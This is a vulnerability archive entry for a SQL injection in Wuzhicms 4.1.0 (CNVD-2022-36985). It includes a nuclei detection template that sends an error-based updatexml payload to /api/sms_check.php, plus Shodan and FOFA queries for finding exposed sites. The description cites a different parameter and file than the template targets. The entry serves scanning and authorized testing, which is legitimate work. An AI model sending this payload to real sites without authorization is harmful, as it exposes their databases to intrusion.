---
title: 'CNVD-2022-36985: Wuzhicms 4.1.0 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: wuzhicms
product: Wuzhicms 4.1.0
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2022/CNVD-2022-36985.yaml
biupoc_url: https://poc.biu.life/ti/Ne8S8bKvl6X_0_-QAV16MQDgPghFGQs2DZe4iutDMBebXiu4Gw9gIEaa9m6-GHmVdCXc1x4aLPrK8s9isbbuwZCqsJ9MUAI
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2022-36985
- https://vulnerability.circl.lu/vuln/cnvd-2022-36985
- https://www.imeic.cn/xxzx/info/1150/1069.htm
- http://www.phic.org.cn/wsxxh/wzaqgl/202408/P020240819549225562178.pdf
- https://secdomain.com/pdf/202205-02.pdf
- https://github.com/wuzhicms/wuzhicms/issues/149
- https://github.com/projectdiscovery/nuclei-templates/issues/13550
---

# CNVD-2022-36985: Wuzhicms 4.1.0 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ne8S8bKvl6X_0_-QAV16MQDgPghFGQs2DZe4iutDMBebXiu4Gw9gIEaa9m6-GHmVdCXc1x4aLPrK8s9isbbuwZCqsJ9MUAI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Wuzhicms 4.1.0
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Wuzhicms 4.1.0 contains a SQL injection vulnerability via the grouppid parameter of /coreframe/app/member/admin/group.php. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: CNVD-2022-36985

info:
  name: Wuzhicms 4.1.0 - SQL Injection
  author: princechaddha
  severity: critical
  description: |
    Wuzhicms 4.1.0 contains a SQL injection vulnerability via the grouppid parameter of /coreframe/app/member/admin/group.php. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://github.com/wuzhicms/wuzhicms/issues/184
    - https://vulners.com/cnvd/CNVD-2022-36985
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
    cpe: cpe:2.3:a:wuzhicms:wuzhicms:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"Wuzhicms"
    fofa-query: title="Wuzhicms"
    product: wuzhicms
    vendor: wuzhicms
  tags: cnvd,cnvd2022,wuzhicms,sqli,vuln
variables:
  num: "999999999"

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/sms_check.php?param=1%27%20and%20updatexml(1,concat(0x7e,(SELECT%20md5({{num}})),0x7e),1)--%20"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'c8c605999f3d8352d7bb792cf3fdb25'

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100c775900b9df37a96ab27145243659eda73dc9082d9e4afab0abf47ce4bab748b022100b9065b0ce39550c3e887049a1196efb888aa8768b789513134b0b94af10e2354:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2022-36985-wuzhicms-4-1-0-sql-injection.yaml`](../../pocs/2025/2025_cnvd-2022-36985-wuzhicms-4-1-0-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2022/CNVD-2022-36985.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2022-36985
- https://vulnerability.circl.lu/vuln/cnvd-2022-36985
- https://www.imeic.cn/xxzx/info/1150/1069.htm
- http://www.phic.org.cn/wsxxh/wzaqgl/202408/P020240819549225562178.pdf
- https://secdomain.com/pdf/202205-02.pdf
- https://github.com/wuzhicms/wuzhicms/issues/149
- https://github.com/projectdiscovery/nuclei-templates/issues/13550
